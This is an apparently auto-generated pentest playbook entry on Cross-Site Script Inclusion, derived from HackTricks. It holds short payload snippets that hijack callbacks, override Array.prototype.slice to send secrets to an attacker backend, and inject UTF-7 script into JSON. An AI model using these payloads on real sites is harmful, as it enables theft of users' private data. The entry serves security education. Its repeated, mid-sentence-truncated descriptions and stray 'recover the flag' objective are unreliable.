# XSSI (Cross-Site Script Inclusion)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-27A44F69DFF229C2`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/xssi-cross-site-script-inclusion.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xssi-cross-site-script-inclusion.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Cross-Site Script Inclusion (XSSI) is a vulnerability that arises from the nature of the script tag in HTML. Unlike most resources, which are subject to the Same-Origin Policy (SOP), scripts can be included from different domains. This behavior is intended to facilitate the use of libraries and other resources hosted on different servers but also introduces a potential security risk.

## Concept

Cross-Site Script Inclusion (XSSI) is a vulnerability that arises from the nature of the script tag in HTML. Unlike most resources, which are subject to the Same-Origin Policy (SOP), scripts can be included from different domains. This behavior is intended to facilitate the use of libraries and other resources hosted on different servers but also introduces a potential security risk.

## Objective

Reproduce the documented solution for XSSI (Cross-Site Script Inclusion) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Regular XSSI
- Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI
- Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI (command 2)
- Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI (command 3)

## Tools

burpsuite, file

## Phases

### analysis: Regular XSSI

In this approach, private information is embedded within a globally accessible JavaScript file. Attackers can identify these files using methods like file reading, keyword searches, or regular expressions. Once located, the script containing private information can be included in malicious content, allowing unauthorized access to sensitive data. An example exploitation technique is shown below:

Documented artifact:

 alert(JSON.stringify(confidential_keys[0]));

### analysis: Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. This process can be automated using tools like the DetectDynamicJS Burp extension. If confidential data is stored in a global variable, it can be exploited using similar methods to

Documented artifact:

      var angular = function () { return 1; };
      angular.callbacks = function () { return 1; };
      angular.callbacks._7 = function (leaked) {
          alert(JSON.stringify(leaked));
      };

### analysis: Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI (command 2)

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. This process can be automated using tools like the DetectDynamicJS Burp extension. If confidential data is stored in a global variable, it can be exploited using similar methods to

Documented artifact:

      leak = function (leaked) {
          alert(JSON.stringify(leaked));
      };

### analysis: Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI (command 3)

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. This process can be automated using tools like the DetectDynamicJS Burp extension. If confidential data is stored in a global variable, it can be exploited using similar methods to

```javascript
Array.prototype.slice = function(){
  // leaks ["secret1", "secret2", "secret3"]
  sendToAttackerBackend(this);
};
```

### analysis: Non-Script-XSSI

Takeshi Terada's research introduces another form of XSSI, where Non-Script files, such as CSV, are leaked cross-origin by being included as sources in a script tag. Historical instances of XSSI, such as Jeremiah Grossman’s 2006 attack to read a complete Google address book and Joe Walker’s 2007 JSON data leak, highlight the severity of these threats. Additionally, Gareth Heyes describes an attack variant involving UTF-7 encoded JSON to escape the JSON format and execute scripts, effective in ce

Documented artifact:

**Expected:** [{'friend':'luke','email':'+ACcAfQBdADsAYQBsAGUAcgB0ACgAJwBNAGEAeQAgAHQAaABlACAAZgBvAHIAYwBlACAAYgBlACAAdwBpAHQAaAAgAHkAbwB1ACcAKQA7AFsAewAnAGoAbwBiACcAOgAnAGQAbwBuAGU-'}]

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/xssi-cross-site-script-inclusion.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xssi-cross-site-script-inclusion.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
